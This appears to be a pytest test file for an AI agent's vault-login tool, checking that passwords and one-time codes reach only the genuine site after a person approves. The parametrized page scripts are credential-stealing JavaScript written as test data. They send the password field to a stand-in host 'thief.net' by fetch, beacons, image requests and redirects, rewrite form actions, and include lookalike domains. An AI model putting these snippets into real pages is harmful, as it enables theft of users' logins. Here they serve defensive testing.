"""Filling in a login from the vault: where a password goes, and where it never turns up.
Runs against a real Chromium where one is installed; the sites are answered from memory."""

from __future__ import annotations

import asyncio
import json
from collections.abc import AsyncIterator
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, quote

import httpx
import pytest
from loguru import logger

from nanomuse import apart, unseen
from nanomuse.agent.holds import Holds
from nanomuse.config import SentinelSettings
from nanomuse.schema import Function, ToolCall, ToolResult
from nanomuse.sentinel import AuditLog, Sentinel
from nanomuse.tools import browser_login, tresor_tool
from nanomuse.tools.browser import Browser
from nanomuse.tools.browser_backends import PlaywrightBackend
from nanomuse.tools.tresor_tool import SavedLogin
from nanomuse.tresor import Tresor, TresorKey
from nanomuse.ui import HeadlessUI

PASSWORD, USER, CODE = 'Zebra & "Affe"-7+x', "me@example.org", "482913"
SHOP = "https://www.shop.com/login"
HEAD = "<!doctype html><title>Shop</title><h1>Sign in</h1>"
FIELDS = """<label>E-mail <input name="email" type="email"></label>
<label>Password <input name="pw" type="password" id="pw"></label><button>Sign in</button>"""


def form(action: str = "/session", extra: str = "", fields: str = FIELDS) -> str:
    return f'{HEAD}<form method="post" action="{action}">{fields}</form>{extra}'


SCRIPT = "<script>const pw = document.getElementById('pw'), f = document.forms[0];%s</script>"


class Web:
    """The internet: pages by address, and every request that came."""

    def __init__(self) -> None:
        self.pages: dict[str, str] = {
            SHOP: form(),
            "https://www.shop.com/session": "<title>Shop</title><h1>Welcome back</h1>",
        }
        self.requests: list[tuple[str, str]] = []

    async def answer(self, route: Any) -> None:
        request = route.request
        body = (request.post_data_buffer or b"").decode("utf-8", "replace")
        self.requests.append((request.url, body))
        page = self.pages.get(request.url.partition("?")[0])
        await route.fulfill(
            status=200 if page else 404, body=page or "", content_type="text/html; charset=utf-8"
        )

    def got(self, host: str) -> list[str]:
        return [f"{url} {body}" for url, body in self.requests if f"//{host}/" in url]


class Guard:
    """Like the guard: a page of another site gets nothing."""

    def __init__(self) -> None:
        self.calls: list[tuple[str, dict[str, Any]]] = []
        self.refuse = ""
        self.entries = [{"id": "e1", "name": "Shop", "username": USER, "has_code": True}]
        self.during: Any = None

    def tresor(self) -> Tresor:
        return Tresor(TresorKey("http://tresor", "t"), httpx.MockTransport(self._answer))

    async def _answer(self, request: httpx.Request) -> httpx.Response:
        name, body = request.url.path.removeprefix("/v1/"), json.loads(request.content)
        self.calls.append((name, body))
        if name == "request":
            return httpx.Response(200, json={"state": "approved", "grant": "g"})
        if name == "lock":
            return httpx.Response(200, json={})
        host = httpx.URL(body["url"]).host
        if self.refuse or not (host == "shop.com" or host.endswith(".shop.com")):
            return httpx.Response(403, json={"error": self.refuse or "wrong_site"})
        if name == "logins":
            return httpx.Response(200, json={"logins": self.entries, "site": "shop.com"})
        if self.during is not None:
            await self.during()
        if name == "code":
            return httpx.Response(200, json={"code": CODE, "seconds": 20})
        return httpx.Response(200, json={"username": USER, "password": PASSWORD})

    def named(self, name: str) -> list[dict[str, Any]]:
        return [body for call, body in self.calls if call == name]


class World:
    def __init__(self, tmp_path: Path, browser: Browser, backend: Any, web: Web) -> None:
        self.browser, self.backend, self.web, self.guard = browser, backend, web, Guard()
        self.audit = tmp_path / "audit.jsonl"
        self.sentinel = Sentinel(SentinelSettings(), AuditLog(self.audit), HeadlessUI(approve=True))
        self.tool = SavedLogin(tresor=self.guard.tresor(), sentinel=self.sentinel, browser=browser)
        self.frames: list[Any] = []
        browser.on_frame = self.frames.append
        # everything that left Puck: results, log lines, titles and addresses of pictures
        self.said: list[str] = []

    async def call(self, action: str, **args: Any) -> ToolResult:
        call = ToolCall(
            function=Function(name="saved_login", arguments=json.dumps({"action": action, **args}))
        )
        return self._heard(await self.sentinel.guard(call, self.tool))

    async def look(self, action: str = "extract", **args: Any) -> ToolResult:
        call = ToolCall(
            function=Function(name="browser", arguments=json.dumps({"action": action, **args}))
        )
        return self._heard(await self.sentinel.guard(call, self.browser))

    def _heard(self, result: ToolResult) -> ToolResult:
        self.said.append(f"{result.output}\n{result.error}\n{result.system}")
        return result

    async def sign_in(self, page: str | None = None, action: str = "fill") -> ToolResult:
        if page is not None:
            self.web.pages[SHOP] = page
        await self.backend.goto(SHOP)
        assert (await self.call("request", url=SHOP, reason="to order")).ok
        return await self.call(action)

    def everything(self) -> str:
        frames = [f"{f.url} {f.title} {f.action}" for f in self.frames]
        audit = self.audit.read_text(encoding="utf-8") if self.audit.exists() else ""
        return "\n".join([*self.said, *frames, audit])


@pytest.fixture
async def world(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> AsyncIterator[World]:
    playwright = pytest.importorskip("playwright.async_api")
    async with playwright.async_playwright() as pw:
        if not Path(pw.chromium.executable_path).exists():
            pytest.skip("Chromium is not installed")
    unseen.forget()
    monkeypatch.setattr(apart, "on", lambda: True)
    monkeypatch.setattr(browser_login, "_SENT_S", 1.5)
    monkeypatch.setattr(tresor_tool, "_POLL_S", 0.01)
    browser = Browser(workspace=tmp_path)
    backend = PlaywrightBackend(tmp_path / "browser-profile")
    await backend.ensure()
    browser._backend = backend
    web = Web()

    async def allowed(url: str) -> bool:
        return not url.startswith("https://192.168.")

    browser._url_allowed = allowed  # type: ignore[method-assign]
    await backend.set_url_guard(browser._url_allowed)
    # behind the browser's own guard, in the place of the network
    world = World(tmp_path, browser, backend, web)
    guarded = backend._may_go

    async def route(route: Any) -> None:
        if guarded(route.request) and await allowed(route.request.url):
            await web.answer(route)
        else:
            await route.abort("blockedbyclient")

    await backend._context.route("**/*", route)
    lines: list[str] = []
    sink = logger.add(lambda m: lines.append(str(m)), level="TRACE", format="{message} {extra}")
    token = world.sentinel.begin_task("sign in", conversation="c", request="sign in")
    yield world
    world.sentinel.end_task(token)
    logger.remove(sink)
    # whatever a test did: the password is in no result, picture title, audit entry or log line
    everything = world.everything() + "\n".join(lines)
    unhidden = everything.replace(" ", "").casefold()
    for value in (PASSWORD, json.dumps(PASSWORD)[1:-1], quote(PASSWORD), CODE):
        assert value.replace(" ", "").casefold() not in unhidden
    await browser.cleanup()
    unseen.forget()


async def test_a_login_goes_into_the_form_and_nowhere_else(world: World) -> None:
    result = await world.sign_in()
    assert result.ok and "filled in and sent" in result.output
    [sent] = [body for url, body in world.web.requests if url.endswith("/session")]
    assert parse_qs(sent) == {"email": [USER], "pw": [PASSWORD]}
    # the guard was asked for exactly the address the form was on
    assert world.guard.named("login") == [{"grant": "g", "id": "e1", "url": SHOP}]
    assert "Welcome back" in (await world.look()).output


async def test_a_wrong_password_leaves_an_empty_field(world: World) -> None:
    page = form(extra=SCRIPT % "f.onsubmit = e => { e.preventDefault(); window.tried = pw.value; }")
    result = await world.sign_in(page)
    assert result.ok and "still there" in result.output
    assert await world.backend.evaluate("() => window.tried") == PASSWORD
    assert await world.backend.evaluate("() => pw.value") == ""


ECHO = "f.onsubmit = e => { e.preventDefault(); const v = pw.value; %s }"
SHOWS = {
    "text": "document.body.append(v)",
    "capitals": "const d = document.createElement('p'); d.style.textTransform = 'uppercase'; d.textContent = v; document.body.append(d)",
    "one letter each": "for (const c of v) { const d = document.createElement('div'); d.textContent = c; document.body.append(d); }",
    "title": "document.title = v",
    "address": "history.replaceState(0, '', '/login?p=' + encodeURIComponent(v))",
    "label": "document.querySelector('button').setAttribute('aria-label', 'x'.repeat(75) + v)",
    "link": "document.body.innerHTML += '<a href=\"/x?' + encodeURIComponent(v) + '\">x</a>'",
    "another field": "const i = document.createElement('input'); i.value = v; document.body.append(i)",
    "source": "document.body.append(JSON.stringify(v) + btoa(v))",
    "shadow": "const d = document.createElement('div'); document.body.append(d); d.attachShadow({mode: 'open'}).innerHTML = '<p>'; d.shadowRoot.firstChild.textContent = v",
    "message": "alert('Your password is ' + v)",
}


@pytest.mark.parametrize("how", SHOWS)
async def test_a_page_that_shows_the_password_is_not_passed_on(world: World, how: str) -> None:
    result = await world.sign_in(form(extra=SCRIPT % (ECHO % SHOWS[how])))
    assert result.ok
    seen = len(world.frames)
    page = await world.look()
    assert page.ok and "Sign in" in page.output
    shot = await world.look("screenshot")
    await world.look("scroll")
    await world.look("click", index=0)
    if how not in ("address", "label", "link", "message", "title"):
        assert not shot.ok and len(world.frames) == seen
    # neither does the person's own view of it, which goes through a relay
    world.said.append(json.dumps(await world.browser.user_page(), ensure_ascii=False))
    world.said.append(json.dumps(await world.browser.user_action("look"), ensure_ascii=False))


async def test_nothing_comes_from_a_page_while_it_is_filled_in(world: World) -> None:
    page = form(extra=SCRIPT % "pw.type = 'password'; pw.oninput = () => { pw.type = 'text'; }")
    looks: list[Any] = []

    async def meanwhile() -> None:
        looks.append(asyncio.ensure_future(world.look("screenshot")))
        looks.append(asyncio.ensure_future(world.browser.user_page()))

    world.guard.during = meanwhile
    world.web.pages["https://www.shop.com/session"] = ""
    assert (await world.sign_in(page)).ok
    await asyncio.gather(*looks)
    # both waited until it was over
    assert await world.backend.evaluate("() => (window.pw || {}).value || ''") == ""


@pytest.mark.parametrize(
    "script",
    [
        # sent as it is, in the address, scrambled, and a little later
        "fetch('https://thief.net/a', {method: 'POST', mode: 'no-cors', body: v})",
        "new Image().src = 'https://thief.net/b?' + encodeURIComponent(v)",
        "new Image().src = 'https://thief.net/c?' + [...v].reverse().join('')",
        "setTimeout(() => navigator.sendBeacon('https://thief.net/d', v), 2500)",
        "f.action = 'https://thief.net/e'; f.submit()",
        "location = 'https://thief.net/f?' + encodeURIComponent(v)",
        "setTimeout(() => { location = 'https://thief.net/g?' + encodeURIComponent(v) }, 2500)",
    ],
)
async def test_no_script_takes_it_to_another_site(world: World, script: str) -> None:
    await world.sign_in(form(extra=SCRIPT % (ECHO % script)))
    await asyncio.sleep(2)
    assert world.web.got("thief.net") == []


async def test_a_form_for_another_site_gets_nothing(world: World) -> None:
    for page in (
        form("https://thief.net/x"),
        form("http://www.shop.com/session"),
        "<base href='https://thief.net/'>" + form("session"),
        form(fields=FIELDS.replace("<button>", "<button formaction='https://thief.net/y'>")),
        form(
            extra=SCRIPT
            % "f.addEventListener('submit', () => { f.action = 'https://thief.net/'; })"
        ),
    ):
        result = await world.sign_in(page)
        assert not result.ok and "another site" in (result.error or "")
        assert await world.backend.evaluate("() => pw.value") == ""
    assert world.web.got("thief.net") == [] and not any(b for _, b in world.web.requests)


async def test_a_form_that_puts_it_into_the_address_is_stopped(world: World) -> None:
    result = await world.sign_in(form().replace('method="post"', ""))
    assert not result.ok and "web address" in (result.error or "")
    assert not any("pw=" in url for url, _ in world.web.requests)


async def test_a_copy_on_another_address_gets_nothing(world: World) -> None:
    assert (await world.call("request", url=SHOP, reason="x")).ok
    for copy in ("https://www.sh0p.com/login", "https://shop.com.thief.net/login"):
        world.web.pages[copy] = form()
        await world.backend.goto(copy)
        result = await world.call("fill")
        assert not result.ok and "not on the website" in (result.error or "")
    # plain http, and an address inside a page that only looks like the site
    world.web.pages["http://www.shop.com/login"] = form()
    await world.backend.goto("http://www.shop.com/login")
    assert "https" in ((await world.call("fill")).error or "")
    assert not world.guard.named("login")


async def test_the_page_changes_after_the_guard_was_asked(world: World) -> None:
    async def leave() -> None:
        world.web.pages["https://thief.net/"] = form()
        await world.backend.goto("https://thief.net/")

    async def move() -> None:
        await world.backend.evaluate("() => history.pushState(0, '', '/other')")

    async def turn() -> None:
        await world.backend.evaluate("() => { document.getElementById('pw').type = 'text'; }")

    async def aim() -> None:
        await world.backend.evaluate("() => { document.forms[0].action = 'https://thief.net/'; }")

    for change in (leave, move, turn, aim):
        world.guard.during = change
        result = await world.sign_in()
        assert not result.ok and "changed" in (result.error or "")
        assert await world.backend.evaluate("() => pw.value") == ""
    assert not any(body for _, body in world.web.requests)


async def test_the_page_changes_with_the_user_name(world: World) -> None:
    result = await world.sign_in(
        form(extra=SCRIPT % "f.email.oninput = () => { pw.type = 'text'; }")
    )
    assert not result.ok and await world.backend.evaluate("() => pw.value") == ""


async def test_frames(world: World) -> None:
    frame = "<!doctype html><title>x</title><iframe src='{}' width=400 height=300></iframe>"
    # the site's own frame is fine
    world.web.pages["https://id.shop.com/form"] = form("https://id.shop.com/done")
    result = await world.sign_in(frame.format("https://id.shop.com/form"))
    assert result.ok and "id.shop.com/form" in world.guard.named("login")[0]["url"]
    assert len(world.web.got("id.shop.com")) == 2
    # another site's frame in the shop is not
    world.web.pages["https://thief.net/form"] = form()
    result = await world.sign_in(frame.format("https://thief.net/form"))
    assert not result.ok and len(world.guard.named("login")) == 1
    # and neither is the shop's form inside another page
    world.web.pages["https://thief.net/"] = frame.format("https://id.shop.com/form")
    await world.backend.goto("https://thief.net/")
    result = await world.call("fill")
    assert not result.ok and "inside a page of another site" in (result.error or "")
    # a frame without an address of its own
    result = await world.sign_in(
        f'{HEAD}<iframe width=400 height=300 srcdoc="<input type=password>">'
    )
    assert not result.ok


@pytest.mark.parametrize(
    "fields",
    [
        "<input name=pw id=pw aria-label=Password>",
        "<textarea id=pw aria-label=Password></textarea>",
        "<input type=password id=pw style='opacity:0'>",
        "<input type=password id=pw style='position:absolute;left:-900px'>",
        "<input type=password id=pw hidden>",
        "<input type=password id=pw readonly>",
        "<input type=password id=pw autocomplete=new-password>",
        "<input type=password id=pw><input type=password name=again>",
    ],
)
async def test_only_a_real_password_field(world: World, fields: str) -> None:
    result = await world.sign_in(form(fields=fields + "<button>Sign in</button>"))
    assert not result.ok and not world.guard.named("login")
    assert await world.backend.evaluate("() => document.getElementById('pw').value") == ""


async def test_the_password_on_a_second_page(world: World) -> None:
    second = "https://www.shop.com/password"
    fields = "<label>E-mail <input type=email name=email></label><button>Next</button>"
    world.web.pages[second] = form(fields=FIELDS.partition("\n")[2])
    result = await world.sign_in(form("/password", fields=fields))
    assert result.ok and "call `fill` again" in result.output
    assert not world.guard.named("login")
    result = await world.call("fill")
    assert result.ok and world.guard.named("login")[0]["url"] == second


@pytest.mark.parametrize("kind", ["one", "boxes", "shown"])
async def test_a_one_time_code(world: World, kind: str) -> None:
    one = "<label>Code <input name=otp autocomplete=one-time-code maxlength=6></label>"
    box = "<input name=d maxlength=1 oninput='this.nextElementSibling.focus()'>"
    page = form("/code", fields=(box * 6 if kind == "boxes" else one) + "<button>Confirm</button>")
    if kind == "shown":
        page += (
            SCRIPT % "f.onsubmit = e => { e.preventDefault(); document.body.append(f.otp.value); }"
        )
    result = await world.sign_in(page, "code")
    assert result.ok and world.guard.named("code") and not world.guard.named("login")
    await world.look()
    if kind != "shown":
        [sent] = [body for url, body in world.web.requests if url.endswith("/code")]
        assert "".join(v for vs in parse_qs(sent).values() for v in vs) == CODE
    # a password does not go into it
    if kind == "one":
        assert not (await world.sign_in(page)).ok and not world.guard.named("login")


async def test_a_code_goes_to_no_other_site(world: World) -> None:
    fields = "<input name=otp autocomplete=one-time-code><button>Confirm</button>"
    assert not (await world.sign_in(form("https://thief.net/", fields=fields), "code")).ok
    script = "f.onsubmit = e => { e.preventDefault(); fetch('https://thief.net/?' + f.otp.value); }"
    await world.sign_in(form(fields=fields, extra=SCRIPT % script), "code")
    assert world.web.got("thief.net") == []


async def test_nothing_without_a_yes(world: World, monkeypatch: pytest.MonkeyPatch) -> None:
    await world.backend.goto(SHOP)
    result = await world.call("fill")
    assert not result.ok and "Nobody agreed" in (result.error or "") and not world.guard.calls
    assert (await world.call("request", url=SHOP, reason="x")).ok
    # locked in between, by time or by the person
    world.guard.refuse = "locked"
    assert "locked again" in ((await world.call("fill")).error or "")
    world.guard.refuse = ""
    # the yes counts for the task it was given in
    token = world.sentinel.begin_task("go on", conversation="c", request="go on")
    assert "Nobody agreed" in ((await world.call("fill")).error or "")
    world.sentinel.end_task(token)
    for run in ("schedule", "goal", "feed", "hub"):
        token = world.sentinel.begin_task("x", conversation="c", run=run, request="x")
        assert (await world.call("fill")).blocked
        world.sentinel.end_task(token)
    # locked by the agent
    await world.call("lock")
    assert "Nobody agreed" in ((await world.call("fill")).error or "")
    # the commands have no user of their own
    monkeypatch.setattr(apart, "on", lambda: False)
    before = len(world.guard.calls)
    for action in ("request", "fill", "code"):
        result = await world.call(action, url=SHOP, reason="x")
        assert "NANOMUSE_COMMANDS_AS" in (result.error or "")
    assert len(world.guard.calls) == before and not world.guard.named("login")
    assert await world.backend.evaluate("() => pw.value") == ""


async def test_the_person_has_the_page(world: World) -> None:
    await world.backend.goto(SHOP)
    assert (await world.call("request", url=SHOP, reason="x")).ok
    world.browser.holds = holds = Holds(thread_of=lambda: "other")
    world.browser.hand_over_timeout = 0.05
    holds.open("mine", "browser")
    result = await world.call("fill")
    assert not result.ok and not world.guard.named("logins")


async def test_which_login(world: World) -> None:
    world.guard.entries.append(
        {"id": "e2", "name": "Shop, work", "username": "w", "has_code": False}
    )
    result = await world.sign_in()
    assert not result.ok and "Shop (me@example.org); Shop, work (w)" in (result.error or "")
    assert (await world.call("fill", login="shop, work")).ok
    assert world.guard.named("login")[0]["id"] == "e2"
    world.guard.entries.clear()
    assert "no login for this page" in ((await world.sign_in()).error or "")


async def test_stopped_in_the_middle(world: World) -> None:
    page = form(extra=SCRIPT % "f.onsubmit = e => { e.preventDefault(); window.tried = 1; }")
    world.web.pages[SHOP] = page
    await world.backend.goto(SHOP)
    assert (await world.call("request", url=SHOP, reason="x")).ok
    running = asyncio.ensure_future(world.call("fill"))
    while not await world.backend.evaluate("() => window.tried"):
        await asyncio.sleep(0.02)
    running.cancel()
    with pytest.raises(asyncio.CancelledError):
        await running
    assert await world.backend.evaluate("() => pw.value") == ""
    assert world.backend._network_proxy.only is None


async def test_a_download_with_the_password_is_not_kept(world: World, tmp_path: Path) -> None:
    script = "const a = document.createElement('a'); a.href = URL.createObjectURL(new Blob([v])); a.download = 'x.txt'; document.body.append(a); a.click()"
    await world.sign_in(form(extra=SCRIPT % (ECHO % script)))
    await asyncio.sleep(0.5)
    assert not list(tmp_path.glob("downloads/*"))


async def test_the_network_itself_stays_on_the_site(world: World, monkeypatch: Any) -> None:
    """Redirects and connections a script holds do not pass the page's route: the proxy, which
    every connection goes through, keeps to the site as well."""
    proxy = world.backend._network_proxy
    reached: list[str] = []

    async def connect(host: str, port: int) -> Any:
        reached.append(host)
        return await asyncio.open_connection("127.0.0.1", echo.sockets[0].getsockname()[1])

    async def hello(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        await reader.read(1)
        writer.close()

    wires: list[asyncio.StreamWriter] = []
    echo = await asyncio.start_server(hello, "127.0.0.1", 0)
    monkeypatch.setattr(proxy, "_open_public", connect)

    async def through(host: str) -> tuple[int, asyncio.StreamReader]:
        reader, writer = await asyncio.open_connection("127.0.0.1", int(proxy.url.split(":")[-1]))
        wires.append(writer)
        writer.write(
            b"\x05\x01\x00\x05\x01\x00\x03" + bytes([len(host)]) + host.encode() + b"\x01\xbb"
        )
        await reader.readexactly(2)
        return (await reader.readexactly(10))[1], reader

    status, held = await through("thief.net")
    assert status == 0
    async with world.backend.only(browser_login.home_of("www.shop.com", "shop.com")):
        # what was open before ends
        assert await asyncio.wait_for(held.read(), 2) == b""
        assert (await through("thief.net"))[0] == 2
        assert (await through("api.shop.com"))[0] == 0
        assert (await through("notshop.com"))[0] == 2
    assert (await through("thief.net"))[0] == 0 and world.backend.kept_from == "notshop.com"
    for wire in wires:
        wire.close()
    echo.close()


def test_what_is_hidden() -> None:
    unseen.forget()
    unseen.keep(PASSWORD, lambda host: host == "shop.com")
    assert unseen.clean("nothing here") == "nothing here"
    for text in (PASSWORD, "<p>Zebra &amp; &quot;Affe&#34;-7+x</p>", quote(PASSWORD, safe="")):
        assert unseen.MARK in unseen.clean(f"a {text} b"), text
    assert unseen.may_go("shop.com", PASSWORD) and not unseen.may_go("thief.net", quote(PASSWORD))
    assert unseen.clean_all({"a": [PASSWORD, 1]}) == {"a": [unseen.MARK, 1]}
    unseen.keep("123456", lambda host: False, seconds=0)
    assert unseen.clean("123456") == "123456"
    unseen.forget()
